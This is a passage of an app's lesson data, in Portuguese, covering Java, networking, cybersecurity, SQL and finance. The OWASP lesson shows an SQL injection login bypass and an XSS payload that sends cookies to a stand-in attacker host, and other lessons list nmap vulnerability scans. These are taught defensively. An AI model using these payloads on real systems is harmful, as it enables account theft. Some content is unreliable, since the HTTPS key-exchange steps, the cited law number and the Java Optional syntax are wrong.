    public void depositar(double valor) {
        super.depositar(valor);
        saldo += valor * juros;  // comportamento estendido
    }
}</pre>
<h2>Abstract e Interface</h2>
<pre>public abstract class Forma {
    public abstract double area();   // sem corpo

    public void desenhar() {          // com corpo
        System.out.println("Desenhando forma");
    }
}

public interface Transportavel {
    void transportar();
}</pre>
<div class="tip">💡 <code>abstract</code> força subclasses a implementar; <code>interface</code> define um contrato de capacidades. Java só permite herança simples de classes, mas múltiplas interfaces.</div>`
    },
    {
      id: 'jv-5', title: 'Collections Framework e Map', minutes: 24,
      content: `
<h2>O ecossistema de coleções</h2>
<pre>List   → lista ordenada, pode repetir      (ArrayList, LinkedList)
Set    → sem duplicatas                    (HashSet, TreeSet)
Map    → chave → valor                     (HashMap, TreeMap)
Queue  → fila                              (LinkedList, PriorityQueue)</pre>
<h2>HashMap na prática</h2>
<pre>import java.util.HashMap;

HashMap&lt;String, Integer&gt; idades = new HashMap&lt;&gt;();
idades.put("Ana", 30);
idades.put("Bruno", 25);

System.out.println(idades.get("Ana"));       // 30
System.out.println(idades.containsKey("Ana")); // true
System.out.println(idades.size());             // 2

// percorrendo
for (Map.Entry&lt;String, Integer&gt; e : idades.entrySet()) {
    System.out.println(e.getKey() + " = " + e.getValue());
}</pre>
<h2>HashSet</h2>
<pre>HashSet&lt;String&gt; unicos = new HashSet&lt;&gt;();
unicos.add("A");
unicos.add("A");   // ignorado!
unicos.add("B");
// size() = 2</pre>
<h2>Escolhendo a estrutura</h2>
<ul>
<li>Precisa de ordem e acessos por posição? → <code>ArrayList</code></li>
<li>Só quer unicidade? → <code>HashSet</code></li>
<li>Chave → valor? → <code>HashMap</code></li>
<li>Precisa ordenado? → <code>TreeMap</code> / <code>TreeSet</code></li>
</ul>
<div class="tip">💡 Estrutura de dados errada = performance ruim. Essa decisão é parte do trabalho do engenheiro.</div>`
    },
    {
      id: 'jv-6', title: 'Exceções e Java avançado', minutes: 24,
      content: `
<h2>Tratamento de erros</h2>
<pre>try {
    int r = 10 / 0;                    // ArithmeticException
    String s = null;
    s.length();                        // NullPointerException
} catch (ArithmeticException e) {
    System.out.println("Divisão por zero: " + e.getMessage());
} catch (Exception e) {
    System.out.println("Erro: " + e);
} finally {
    System.out.println("Sempre executa");
}</pre>
<h2>Checked vs Unchecked</h2>
<ul>
<li><strong>Checked:</strong> compilador obriga a tratar (<code>IOException</code>).</li>
<li><strong>Unchecked (RuntimeException):</strong> bugs de lógica (<code>NullPointerException</code>).</li>
</ul>
<h2>Lançando</h2>
<pre>public void sacar(double valor) throws SaldoInsuficienteException {
    if (valor &gt; saldo) {
        throw new SaldoInsuficienteException("Saldo insuficiente");
    }
}</pre>
<h2>try-with-resources</h2>
<pre>try (Scanner sc = new Scanner(System.in);
     BufferedWriter w = Files.newBufferedWriter(caminho)) {
    // fecha automaticamente!
}</pre>
<h2>Optional (evitar null)</h2>
<pre>Optional&lt;String&gt; nome = Optional.ofNullable(entrada);
String resultado = nome.orElse("Anônimo");
nome.ifPresent(n =&gt; System.out.println(n));</pre>
<div class="tip">💡 <code>Optional</code> torna a ausência de valor explícita no tipo — adeus NullPointerException silenciosa.</div>`
    }
  ]
},

// ============================================================
// 5. REDES DE COMPUTADORES
// ============================================================
{
  id: 'redes',
  name: 'Redes de Computadores',
  icon: '🌐',
  tag: 'Fundamental',
  duration: '240 dias',
  category: 'Infraestrutura',
  desc: 'Como dados viajam: TCP/IP, DNS, HTTP, modelos OSI e arquitetura da internet.',
  lessons: [
    {
      id: 'rd-1', title: 'O que é uma rede?', minutes: 10,
      content: `
<h2>Conectando máquinas</h2>
<p>Uma rede é um conjunto de dispositivos connected que podem trocar dados. Sem redes: sem internet, sem streaming, sem este app se ele buscar dados online.</p>
<h2>Tipos</h2>
<ul>
<li><strong>PAN:</strong> pessoal (Bluetooth, fone).</li>
<li><strong>LAN:</strong> local (sua casa, escritório, escola).</li>
<li><strong>MAN:</strong> metropolitana (cidade).</li>
<li><strong>WAN:</strong> ampla (a internet inteira).</li>
</ul>
<h2>Topologias</h2>
<ul>
<li><strong>Barramento:</strong> todos num cabo único (barato, frágil).</li>
<li><strong>Estrela:</strong> todos num switch central (padrão atual).</li>
<li><strong>Anel:</strong> cada nó conecta dois (raro hoje).</li>
<li><strong>Malha:</strong> conexões múltiplas (roteadores de internet).</li>
</ul>
<h2>Dispositivos</h2>
<ul>
<li><strong>Hub:</strong> repete dados para todos (burro, perigoso).</li>
<li><strong>Switch:</strong> envia só ao destino correto (inteligente, camada 2).</li>
<li><strong>Roteador:</strong> conecta redes diferentes (camada 3).</li>
<li><strong>Access Point:</strong> dá acesso wireless.</li>
<li><strong>Modem:</strong> converte sinal digital ↔ analógico.</li>
</ul>
<div class="tip">💡 Diferença chave: switch decide por MAC (dentro da rede); roteador decide por IP (entre redes).</div>`
    },
    {
      id: 'rd-2', title: 'Modelo OSI e TCP/IP', minutes: 14,
      content: `
<h2>Os 7 layers do modelo OSI</h2>
<p>Forma padrão de pensar comunicação de rede, do físico à aplicação:</p>
<pre>7. Aplicação  → HTTP, FTP, SMTP (o que você usa)
6. Apresentação → SSL/TLS, formatação de dados
5. Sessão     → abre/fecha conversas
4. Transporte → TCP/UDP (portas, confiabilidade)
3. Rede       → IP (endereçamento e roteamento)
2. Enlace     → Ethernet, MAC (quadros, switch)
1. Físico     → bits, cabos, sinais, fibra</pre>
<h2>Modelo TCP/IP (prático, 4/5 camadas)</h2>
<pre>Aplicação  (HTTP, DNS, SMTP...)
Transporte (TCP, UDP)
Internet   (IP)
Acesso     (Ethernet, Wi-Fi)</pre>
<h2>Como uma mensagem viaja (encapsulação)</h2>
<p>Quando você envia um e-mail, os dados passam por cada camada e ganham um "embrulho" (header):</p>
<ol>
<li>Seus dados (Aplicação)</li>
<li>+ header TCP → segmento</li>
<li>+ header IP → pacote</li>
<li>+ header Ethernet → quadro</li>
<li>+ bits → fio/luz</li>
</ol>
<p>Na chegada, o processo inverso (desencapsulação) remove cada camada.</p>
<div class="tip">💡 Mnemônico OSI (de cima para baixo): <strong>A</strong>lguns <strong>P</strong>essoas <strong>S</strong>ão <strong>T</strong>ão <strong>R</strong>icas <strong>E</strong> <strong>F</strong>elizes (Aplicação, Apresentação, Sessão, Transporte, Rede, Enlace, Físico).</div>`
    },
    {
      id: 'rd-3', title: 'IP, subnet e IPv6', minutes: 13,
      content: `
<h2>O que é um endereço IP?</h2>
<p>Todo dispositivo numa rede tem um <strong>IP</strong> — um identificador único, como um endereço de casa.</p>
<h2>IPv4</h2>
<pre>Formato: 4 octetos de 0-255 separados por pontos
Exemplo: 192.168.1.10
Total: 2³² ≈ 4,3 bilhões (esgotou!)</pre>
<h2>IPv6</h2>
<pre>Formato: 8 grupos hexadecimais de 4 dígitos
Exemplo: 2001:0db8:85a3:0000:0000:8a2e:0370:7334
Total: 340 undecillion ( practically infinito)</pre>
<h2>Classes e faixas</h2>
<ul>
<li><strong>Privadas (não aparecem na internet):</strong> 10.x.x.x, 172.16-31.x.x, 192.168.x.x</li>
<li><strong>Loopback:</strong> 127.0.0.1 ("este computador")</li>
<li><strong>APIPA:</strong> 169.254.x.x (sem DHCP — rede com problema)</li>
</ul>
<h2>Sub-rede (subnet mask)</h2>
<p>Divide uma rede em pedaços. <code>/24</code> = 255.255.255.0 → 254 hosts válidos.</p>
<pre>IP:      192.168.1.10
Mask:    255.255.255.0  (/24)
Rede:    192.168.1.0
Broadcast: 192.168.1.255</pre>
<h2>NAT</h2>
<p>Seu roteador tem um IP público; seus dispositivos têm IPs privados. O NAT traduz — por isso milhares de casas compartilham um único IP público.</p>
<div class="tip">💡 192.168.0.1 ou 192.168.1.1? Quase todo roteador residencial usa um desses como gateway.</div>`
    },
    {
      id: 'rd-4', title: 'TCP e UDP', minutes: 12,
      content: `
<h2>Camada de transporte</h2>
<p>Enquanto o IP entrega pacotes, o <strong>TCP/UDP</strong> garante como entregar — e para qual aplicação (porta).</p>
<h2>TCP (Transmission Control Protocol)</h2>
<ul>
<li><strong>Confiável:</strong> garante chegada, ordem e reenvio.</li>
<li><strong>Conexão:</strong> handshake de 3 vias antes de enviar.</li>
<li><strong>Mais lento</strong> (controle extra).</li>
<li>Uso: web (HTTP), e-mail, arquivos.</li>
</ul>
<h2>Handshake TCP (3-way)</h2>
<pre>Cliente → Servidor: SYN
Servidor → Cliente: SYN-ACK
Cliente → Servidor: ACK
// conexão estabelecida!</pre>
<h2>UDP (User Datagram Protocol)</h2>
<ul>
<li><strong>Sem conexão:</strong> dispara e torce.</li>
<li><strong>Rápido:</strong> sem controle, sem reenvio.</li>
<li>Uso: streaming, jogos, VoIP, DNS.</li>
</ul>
<h2>Portas</h2>
<pre>22   → SSH
25/587 → SMTP (e-mail)
53   → DNS
80   → HTTP
443  → HTTPS</pre>
<div class="tip">💡 Regra: TCP quando a chegada importa; UDP quando a velocidade importa. Streaming tolera perda; download de arquivo, não.</div>`
    },
    {
      id: 'rd-5', title: 'DNS, HTTP e HTTPS', minutes: 13,
      content: `
<h2>DNS — a agenda da internet</h2>
<p>Ninguém digita <code>142.250.78.14</code> para abrir um site. O <strong>DNS</strong> traduz nomes em IPs:</p>
<pre>google.com → pergunta ao resolver → 142.250.78.14 → conecta</pre>
<h2>Resolução recursiva</h2>
<ol>
<li>Navegador pergunta ao sistema (cache)</li>
<li>Sistema pergunta ao resolver do seu ISP</li>
<li>Resolver pergunta às raízes → .com → google.com</li>
<li>Resultado volta com TTL (tempo de cache)</li>
</ol>
<h2>HTTP — o protocolo da web</h2>
<pre>GET /index.html HTTP/1.1     → pedir página
POST /login HTTP/1.1         → enviar dados
Status: 200 OK               → sucesso
Status: 404 Not Found        → não existe
Status: 500 Internal Error   → erro do servidor</pre>
<h2>HTTPS = HTTP + TLS</h2>
<p>O <strong>TLS</strong> criptografa a comunicação: ninguém no meio lê o que troca (senhas, cartões). Certificado digital prova identidade do site.</p>
<div class="tip">💡 Verifique o cadeado 🔒 na barra do navegador — significa HTTPS ativo. Sites sem isso devem ser evitados para dados sensíveis.</div>`
    },
    {
      id: 'rd-6', title: 'Ferramentas de diagnóstico', minutes: 10,
      content: `
<h2>Comandos essenciais</h2>
<pre>ping google.com
→ testa conectividade, mede latência (ms)

ipconfig (Windows) / ip a (Linux)
→ mostra seu IP, máscara, gateway

tracert google.com (Win) / traceroute (Linux)
→ mostra cada salto até o destino

nslookup google.com
→ consulta DNS diretamente

netstat -an
→ conexões abertas e portas escutando

netstat -ano | findstr 443
→ qual processo usa a porta 443</pre>
<h2>Diagnóstico de "sem internet"</h2>
<ol>
<li><code>ping 127.0.0.1</code> → TCP/IP do Windows funciona?</li>
<li><code>ping IP_do_seu roteador</code> → rede local ok?</li>
<li><code>ping 8.8.8.8</code> → saída para internet ok?</li>
<li><code>ping google.com</code> → DNS funciona?</li>
</ol>
<p>Se o passo 3 falha mas o 2 passa → problema é do roteador/ISP. Se só o 4 falha → DNS.</p>
<h2>Outras ferramentas</h2>
<ul>
<li><strong>Wireshark:</strong> análise profunda de pacotes (nível profissional).</li>
<li><strong>curl:</strong> testar APIs pelo terminal.</li>
<li><strong>F12 &gt; Network:</strong> ver requisições do navegador.</li>
</ul>
<div class="tip">💡 Aprender a diagnosticar em camadas (físico → aplicação) economiza horas de "reinicia e reza".</div>`
    }
  ]
},

// ============================================================
// 6. CIBERSEGURANÇA
// ============================================================
{
  id: 'ciber',
  name: 'Cibersegurança',
  icon: '🛡',
  tag: 'Profissional',
  duration: '240 dias',
  category: 'Segurança',
  desc: 'Ataques, defesas, criptografia e ethical hacking — proteja sistemas como um profissional.',
  lessons: [
    {
      id: 'cb-1', title: 'Fundamentos de segurança', minutes: 11,
      content: `
<h2>O tripé CIA</h2>
<p>Toda segurança de informação protege três atributos:</p>
<ul>
<li><strong>Confidencialidade:</strong> só pessoas autorizadas leem.</li>
<li><strong>Integridade:</strong> dados não foram alterados.</li>
<li><strong>Disponibilidade:</strong> o sistema funciona quando precisa.</li>
</ul>
<h2>Ameaças comuns</h2>
<ul>
<li><strong>Malware:</strong> vírus, ransomware, spyware, trojan.</li>
<li><strong>Phishing:</strong> e-mail falso rouba credenciais.</li>
<li><strong>Engenharia social:</strong> manipular pessoas, não sistemas.</li>
<li><strong>Ataque MITM:</strong> interceptar comunicação.</li>
<li><strong>Força bruta:</strong> testar milhões de senhas.</li>
</ul>
<h2>Princípios de defesa</h2>
<ul>
<li><strong>Menor privilégio:</strong> cada usuário/programa só acessa o necessário.</li>
<li><strong>Defense in depth:</strong> várias camadas de proteção.</li>
<li><strong>Zero Trust:</strong> nunca confie, sempre verifique.</li>
</ul>
<h2>Ataque vs Defesa</h2>
<p>Um <strong>hacker ético</strong> (white hat) testa sistemas com autorização para achar falhas antes dos criminosos. Bug bounty e pentest são profissões reais e bem pagas.</p>
<div class="tip">⚖ Nunca teste segurança em sistemas sem autorização por escrito. Isso é crime (no Brasil: Lei 13.303 e art. 154 do Código Penal).</div>`
    },
    {
      id: 'cb-2', title: 'Criptografia:.hash, simétrica e assimétrica', minutes: 14,
      content: `
<h2>Para que serve?</h2>
<p>Criptografia transforma legível (plaintext) em ilegível (ciphertext) sem a chave correta. Base de HTTPS, senhas, blockchain e PIX.</p>
<h2>Hash (mão única)</h2>
<pre>senha: "123456"
SHA-256: "8d969eef6ecad3c29a3a629280e686cf0c3f5d5a86aff3ca12020c923adc6c92"</pre>
<ul>
<li><strong>Irrreversível:</strong> não dá para voltar ao original.</li>
<li><strong>Avalanche:</strong> mudar 1 caractere muda tudo no hash.</li>
<li>Uso: senhas, integridade de arquivos, blockchain.</li>
<li><strong>NUNCA</strong> use MD5/SHA-1 para senhas (quebrados).</li>
</ul>
<h2>Simétrica (mesma chave)</h2>
<pre>AES-256: cifra com chave → decifra com a MESMA chave</pre>
<ul>
<li>Rápida, para grandes volumes.</li>
<li>Problema: como trocar a chave com segurança?</li>
</ul>
<h2>Assimétrica (par de chaves)</h2>
<pre>pública:  compartilha com todos (fecha o cofre)
privada: só você tem (abre o cofre)</pre>
<ul>
<li>RSA, ECC: usada em HTTPS, assinatura digital, PIX.</li>
<li>Lenta → usada só para trocar a chave simétrica.</li>
</ul>
<h2>Na prática (HTTPS)</h2>
<ol>
<li>Servidor apresenta certificado com chave pública.</li>
<li>Navegador gera chave simétrica temporária, cifra com a pública.</li>
<li>Servidor devolve a chave privada → ambos usam simétrica (rápida).</li>
</ol>
<div class="tip">💡 Salt + bcrypt/Argon2: ao guardar senhas, use hash <em>com salt</em> e algoritmo lento de propósito — isso mata ataques de dicionário.</div>`
    },
    {
      id: 'cb-3', title: 'Ataques web: OWASP Top 10', minutes: 14,
      content: `
<h2>O guia oficial de falhas web</h2>
<p>O OWASP lista as 10 falhas mais críticas. Conhecer = se defender (e atacar éticamente).</p>
<h2>1. Injection (SQL Injection)</h2>
<pre>// Vulnerável:
"SELECT * FROM users WHERE user = '" + entrada + "' AND senha = '" + senha + "'"

// Ataque: entrada = "' OR '1'='1' --"
// → SELECT * FROM users WHERE user = '' OR '1'='1' --' AND senha = '...'
// → loga sem senha!</pre>
<p><strong>Defesa:</strong> prepared statements / parametrização. Nunca concatene SQL.</p>
<h2>2. XSS (Cross-Site Scripting)</h2>
<pre>// Ataque: comentário contém
&lt;script&gt;document.location='http://ladrão.com?cookie='+document.cookie&lt;/script&gt;</pre>
<p><strong>Defesa:</strong> escapar saída, Content-Security-Policy.</p>
<h2>3. Auth quebrada</h2>
<p>Senhas fracas, sessões previsíveis, "admin/admin".</p>
<h2>4. Falhas de controle de acesso</h2>
<p>Usuário acessando página de outro mexendo na URL (IDOR).</p>
<h2>5. Configuração insegura</h2>
<p>Padrões de fábrica, serviços abertos, diretórios listáveis.</p>
<h2>6. XSS armazenado e clickjacking</h2>
<p>Código malicioso salvo no site; sites sobrepostos enganam cliques.</p>
<h2>7-10: Deserialização, componentes vulneráveis, log insuficiente, SSRF</h2>
<div class="tip">🛡 Sempre valide <strong>entrada</strong> do usuário e escape <strong>saida</strong>. A regra nº1 da segurança web.</div>`
    },
    {
      id: 'cb-4', title: 'Autenticação e senhas', minutes: 11,
      content: `
<h2>Como guardar senhas corretamente</h2>
<pre>❌ ERRADO: senha = "123456"        (texto puro)
❌ RUIM:    hash MD5("123456")     (rápido, quebrado)
✅ BOM:     bcrypt("123456" + salt) (lento + salt)</pre>
<h2>Ataques a senhas</h2>
<ul>
<li><strong>Dicionário:</strong> lista de senhas comuns (rockyou.txt).</li>
<li><strong>Força bruta:</strong> testa tudo — lento contra bcrypt.</li>
<li><strong>Rainbow tables:</strong> hashes pré-computados — morrem com salt.</li>
<li><strong>Credential stuffing:</strong> senha vazada em um site → testar em outros.</li>
</ul>
<h2>Múltiplos fatores (MFA)</h2>
<p>Algo que você <strong>sabe</strong> (senha) + algo que você <strong>tem</strong> (celular, token) + algo que você <strong>é</strong> (digital). MFA bloqueia 99% dos ataques automatizados.</p>
<h2>Política forte</h2>
<pre>✅ passphrase: "cavalo-bateria-grampo-correto"
❌ "P@ssw0rd1!" (previsível, padrão corporativo velho)</pre>
<h2>Gerenciadores</h2>
<p>Use um (Bitwarden, KeePass, 1Password): senhas únicas por site, geradas aleatoriamente. Você só decora a mestra.</p>
<div class="tip">💡 Senha reutilizada = um vazamento derruba todas as suas contas. Unique password + MFA = 99% mais seguro.</div>`
    },
    {
      id: 'cb-5', title: 'Redes seguras e firewall', minutes: 12,
      content: `
<h2>Firewall</h2>
<p>Filtra tráfego por regras: origem, destino, porta, protocolo.</p>
<pre>Exemplo de regra:
BLOQUEAR entrada de qualquer IP para porta 3389 (RDP)
PERMITIR saída para porta 443 (HTTPS)</pre>
<h2>VPN</h2>
<p>Túnel criptografado entre você e a rede remota. Essencial em Wi-Fi público.</p>
<ul>
<li>OpenVPN, WireGuard (moderno e rápido), IPSec.</li>
</ul>
<h2>Segmentação</h2>
<p>Separar redes: IoT numa VLAN, servidores numa, convidados noutra. Um ataque numa rede não alcança as outras.</p>
<h2>IDS/IPS</h2>
<ul>
<li><strong>IDS</strong> (detecção): observa e alerta.</li>
<li><strong>IPS</strong> (prevenção): alerta E bloqueia.</li>
<li>Snort, Suricata: ferramentas open source padrão.</li>
</ul>
<h2>Hardening básico</h2>
<ul>
<li>Desligar serviços/portas não usados.</li>
<li>Atualizar sempre (patches de segurança!).</li>
<li>Desabilitar senha em branco, SSH por chave.</li>
<li>Logs centralizados.</li>
</ul>
<div class="tip">💡 A maioria dos ataques explora portas abertas por descuido — feche o que não precisa.</div>`
    },
    {
      id: 'cb-6', title: 'Ethical hacking na prática', minutes: 13,
      content: `
<h2>O que faz um pentester</h2>
<ol>
<li><strong>Reconhecimento:</strong> coletar infos (OSINT, whois, shodan).</li>
<li><strong>Escaneamento:</strong> achar portas/serviços (nmap).</li>
<li><strong>Enumeracão:</strong> versões, usuários, compartilhamentos.</li>
<li><strong>Exploração:</strong> tentar obter acesso (metasploit, manual).</li>
<li><strong>Pós-exploração:</strong> manter acesso, escalar privilégios.</li>
<li><strong>Relatório:</strong> documentar tudo com evidências.</li>
</ol>
<h2>nmap — a ferramenta básica</h2>
<pre>nmap 192.168.1.0/24              # descobre hosts
nmap -sV 192.168.1.10            # versões de serviços
nmap -p 1-65535 servidor.com     # todas as portas
nmap --script vuln alvo.com      # scripts de vulnerabilidade</pre>
<h2>Bug bounty</h2>
<p>Empresas pagam por achar falhas: HackerOne, Bugcrowd. Comece em programas educacionais e vá subindo.</p>
<h2>Lab seguro</h2>
<ul>
<li><strong>Kali Linux:</strong> distro com +600 ferramentas de segurança.</li>
<li><strong>DVWA:</strong> "Damn Vulnerable Web App" — web app propositalmente falho para treinar.</li>
<li><strong>TryHackMe / HackTheBox:</strong> máquinas virtuais legais para invadir.</li>
</ul>
<div class="tip">⚖ Ética primeiro: só ataque o que é seu ou tem autorização escrita. Conhecimento sem ética vira processo criminal.</div>`
    }
  ]
},

// ============================================================
// 7. BANCO DE DADOS / SQL
// ============================================================
{
  id: 'sql',
  name: 'Banco de Dados & SQL',
  icon: '🗄',
  tag: 'Essencial',
  duration: '240 dias',
  category: 'Tecnologia',
  desc: 'Modelagem, consultas SQL, índices e transações — onde os dados moram.',
  lessons: [
    {
      id: 'sql-1', title: 'O que é um banco de dados?', minutes: 10,
      content: `
<h2>Dados vs Informação</h2>
<p>Dado bruto ("25", "Rafael") vira informação quando organizado ("Rafael tem 25 anos"). Banco de dados = organização confiável de dados.</p>
<h2>Por não usar planilhas?</h2>
<ul>
<li><strong>Concorrência:</strong> milhares acessam ao mesmo tempo sem corromper.</li>
<li><strong>Integridade:</strong> regras garantem dados válidos.</li>
<li><strong>Segurança:</strong> permissões granulares.</li>
<li><strong>Escala:</strong> milhões de registros.</li>
</ul>
<h2>Tipos</h2>
<ul>
<li><strong>Relacional (SQL):</strong> tabelas com linhas/colunas — PostgreSQL, MySQL, SQL Server, SQLite.</li>
<li><strong>Não relacional (NoSQL):</strong> documentos, chave-valor — MongoDB, Redis.</li>
</ul>
<h2>Chaves</h2>
<ul>
<li><strong>Primária (PK):</strong> identifica cada linha (id). Única, não nula.</li>
<li><strong>Estrangeira (FK):</strong> aponta para PK de outra tabela → relacionamento.</li>
</ul>
<pre>usuarios
id (PK) | nome    | email
1       | Rafael  | rafael@x.com

pedidos
id (PK) | usuario_id (FK → usuarios.id) | total
10      | 1                            | 250.00</pre>
<div class="tip">💡 Relacionamento = dado repetido vira referência. Um usuário, milhares de pedidos — sem duplicar nome/email.</div>`
    },
    {
      id: 'sql-2', title: 'SQL básico: SELECT', minutes: 11,
      content: `
<h2>A consulta mais importante</h2>
<pre>SELECT coluna1, coluna2
FROM tabela
WHERE condicao
ORDER BY coluna
LIMIT n;</pre>
<h2>Exemplos</h2>
<pre>-- todos os usuários
SELECT * FROM usuarios;

-- só nome e email
SELECT nome, email FROM usuarios;

-- com filtro
SELECT * FROM usuarios WHERE idade &gt;= 18;

-- ordenado
SELECT * FROM produtos WHERE preco &lt; 100 ORDER BY preco DESC;

-- os 10 mais caros
SELECT * FROM produtos ORDER BY preco DESC LIMIT 10;</pre>
<h2>Operadores no WHERE</h2>
<pre>= != &gt; &lt; &gt;= &lt;=
AND OR NOT
IN (1, 2, 3)        -- está na lista?
BETWEEN 10 AND 20   -- intervalo
LIKE '%rafa%'       -- texto contém?
LIKE 'A%'           -- começa com A
IS NULL             -- é nulo?</pre>
<h2>Funções de agregação</h2>
<pre>SELECT COUNT(*) FROM usuarios;          -- quantos?
SELECT AVG(preco) FROM produtos;        -- média
SELECT SUM(total) FROM pedidos;         -- soma
SELECT MIN(idade), MAX(idade) FROM usuarios;</pre>
<div class="tip">💡 <code>SELECT *</code> é bom para aprender, ruim em produção — traga só o que precisa.</div>`
    },
    {
      id: 'sql-3', title: 'JOIN: unindo tabelas', minutes: 12,
      content: `
<h2>O poder do relacional</h2>
<p>JOIN combina linhas de duas tabelas usando a chave estrangeira.</p>
<h2>INNER JOIN (só os que têm par)</h2>
<pre>SELECT usuarios.nome, pedidos.total
FROM usuarios
INNER JOIN pedidos ON pedidos.usuario_id = usuarios.id;</pre>
<h2>LEFT JOIN (todos da esquerda + os que tem)</h2>
<pre>-- todos os usuários, mesmo sem pedidos
SELECT usuarios.nome, pedidos.total
FROM usuarios
LEFT JOIN pedidos ON pedidos.usuario_id = usuarios.id;</pre>
<h2>Vários JOINs</h2>
<pre>SELECT u.nome, p.total, c.nome AS categoria
FROM usuarios u
JOIN pedidos p ON p.usuario_id = u.id
JOIN categorias c ON c.id = p.categoria_id
WHERE p.total &gt; 100;</pre>
<h2>Agrupamento</h2>
<pre>-- total gasto por usuário
SELECT u.nome, SUM(p.total) AS gastou
FROM usuarios u
JOIN pedidos p ON p.usuario_id = u.id
GROUP BY u.nome
HAVING SUM(p.total) &gt; 500
ORDER BY gastou DESC;</pre>
<div class="tip">⚠ <code>WHERE</code> filtra linhas ANTES de agrupar; <code>HAVING</code> filtra DEPOIS de agregar. Nunca use WHERE com agregação.</div>`
    },
    {
      id: 'sql-4', title: 'INSERT, UPDATE, DELETE', minutes: 10,
      content: `
<h2>Manipulando dados (DML)</h2>
<pre>-- inserir
INSERT INTO usuarios (nome, email, idade)
VALUES ('Rafael', 'rafa@x.com', 25);

-- inserir vários
INSERT INTO usuarios (nome, email) VALUES
('Ana', 'ana@x.com'),
('Bruno', 'bruno@x.com');

-- atualizar (SEMPRE com WHERE!)
UPDATE usuarios SET idade = 26 WHERE nome = 'Rafael';

-- deletar (SEMPRE com WHERE!)
DELETE FROM usuarios WHERE id = 99;</pre>
<div class="tip">🚨 <code>UPDATE</code>/<code>DELETE</code> sem WHERE afeta a TABELA INTEIRA. Treine em cópia local antes de rodar em produção.</div>
<h2>DDL: definindo estrutura</h2>
<pre>CREATE TABLE produtos (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    nome TEXT NOT NULL,
    preco REAL NOT NULL CHECK (preco &gt;= 0),
    criado_em TIMESTAMP DEFAULT CURRENT_TIMESTAMP
);

ALTER TABLE produtos ADD COLUMN estoque INTEGER DEFAULT 0;

DROP TABLE produtos;  -- apaga tudo!</pre>
<h2>Transações (ACID)</h2>
<pre>BEGIN;
UPDATE contas SET saldo = saldo - 100 WHERE id = 1;
UPDATE contas SET saldo = saldo + 100 WHERE id = 2;
COMMIT;   -- ou ROLLBACK em caso de erro</pre>
<p>ACID: <strong>A</strong>tomicidade, <strong>C</strong>onsistência, <strong>I</strong>solamento, <strong>D</strong>urabilidade — tudo ou nada.</p>`
    },
    {
      id: 'sql-5', title: 'Índices e performance', minutes: 11,
      content: `
<h2>Por que queries lentas?</h2>
<p>Sem índice, o banco lê a tabela inteira (full scan). Com índice, vai direto — como o sumário de um livro vs ler página por página.</p>
<h2>Criando índices</h2>
<pre>CREATE INDEX idx_usuarios_email ON usuarios(email);
CREATE INDEX idx_pedidos_data ON pedidos(criado_em);

-- composto
CREATE INDEX idx_pedidos_usuario_data
ON pedidos(usuario_id, criado_em);</pre>
<h2>Quando usar</h2>
<ul>
<li>Colunas frequentes em WHERE, JOIN, ORDER BY.</li>
<li>Colunas com muitos valores distintos (email, CPF).</li>
<li>NÃO use em colunas pouco consultadas (slow INSERT/UPDATE).</li>
</ul>
<h2>EXPLAIN: veja o plano</h2>
<pre>EXPLAIN QUERY PLAN
SELECT * FROM usuarios WHERE email = 'x@x.com';

-- "SCAN usuarios" = ruim (lê tudo)
-- "SEARCH ... USING INDEX" = ótimo</pre>
<h2>Normalização</h2>
<p>Organizar tabelas para evitar redundância:</p>
<ul>
<li><strong>1FN:</strong> valores atômicos (sem listas numa célula).</li>
<li><strong>2FN:</strong> depende da chave toda.</li>
<li><strong>3FN:</strong> depende só da chave, nada transitivo.</li>
</ul>
<div class="tip">💡 Regra prática: índice em coluna que sempre aparece no WHERE. Mas cuidado — cada índice custa espaço e velocidade de escrita.</div>`
    }
  ]
},

// ============================================================
// 8. FINANÇAS — O CURSO DE 2 HORAS (exato)
// ============================================================
{
  id: 'financas',
  name: 'Curso Financeiro: Rumo ao Milhão',
  icon: '💰',
  tag: 'aulas completas',
  duration: '240 dias',
  category: 'Negócios',
  desc: 'Curso completo em aulas longas e detalhadas: mentalidade, renda extra, investimentos e liberdade financeira.',
  lessons: [
    {
      id: 'fin-1', title: 'Bloco 1: Mentalidade financeira', minutes: 30,
      content: `
<h2>Por que a maioria permanece pobre?</h2>
<p>Não é salário — é <strong>comportamento</strong>. Ricos e pobres recebem o mesmo dinheiro, mas administram diferente. A diferença está nos hábitos.</p>
<h2>Os 3 ativos que todo rico tem</h2>
<ol>
<li><strong>Educação financeira:</strong> entender dinheiro como sistema, não sorte.</li>
<li><strong>Rede de contatos:</strong> oportunidades vêm de pessoas.</li>
<li><strong>Mentalidade de dono:</strong> veem problemas como negócios.</li>
</ol>
<h2>Ativo vs Passivo (a definição de facto)</h2>
<pre>ATIVO  → coloca dinheiro no seu bolso
PASSIVO → tira dinheiro do seu bolso

Casa própria onde você mora? PASSIVO (gasta IPTU, conta, manutenção)
Carro? PASSIVO (desvaloriza, gasolina, seguro)
Ações que pagam dividendos? ATIVO
Seu negócio que fatura sem você? ATIVO</pre>
<h2>A regra do milhão</h2>
<p>O milhão não vem de um salário grande — vem de <strong>juros compostos + aportes constantes + tempo</strong>. Comece hoje, mesmo com R$ 50.</p>
<h2>Diagnóstico rápido</h2>
<ul>
<li>Gasta mais do que ganha? → Emergência primeiro.</li>
<li>Tem dívidas de cartão/cheque especial? → Juros de 300%+ ao ano. Matte as primeiras.</li>
<li>Tem reserva? → 6 meses de custo de vida.</li>
</ul>
<div class="tip">💡 Lição do bloco: antes de investir, organize. Reserva de emergência + dívidas caras zeradas = base para todo o resto.</div>`
    },
    {
      id: 'fin-2', title: 'Bloco 2: Renda extra e extração de valor', minutes: 30,
      content: `
<h2>O maior ativo você: sua habilidade</h2>
<p>O caminho mais rápido ao primeiro capital não é investir — é <strong>ganhar mais</strong>. Invester R$ 100/mês te deixa rico em décadas; aumentar renda em 50% muda tudo.</p>
<h2>5 formas de renda extra escaláveis</h2>
<h3>1. Freelance de habilidade digital</h3>
<p>Programação, design, redação, edição de vídeo, tráfego pago. Plataformas: Workana, 99Freelas, Upwork, Fiverr. Pague um curso específico, entregue resultado, cobre em dólar (upwork) = 3-5x mais.</p>
<h3>2. Produtos digitais</h3>
<p>Crie uma vez, venda infinitas: ebook, curso, template, preset. Mercado: Hotmart, Kiwify, Gumroad. Margem ~95%.</p>
<h3>3. Serviços locais com margem</h3>
<p>Instalação de ar, limpeza especializada, manutenção de PC, dyi. Baixa barreira de entrada, demanda constante.</p>
<h3>4. Arbitragem</h3>
<p>Comprar barato (achados, desapegos, liquidações) e vender caro (marketplace). Comece com R$ 100.</p>
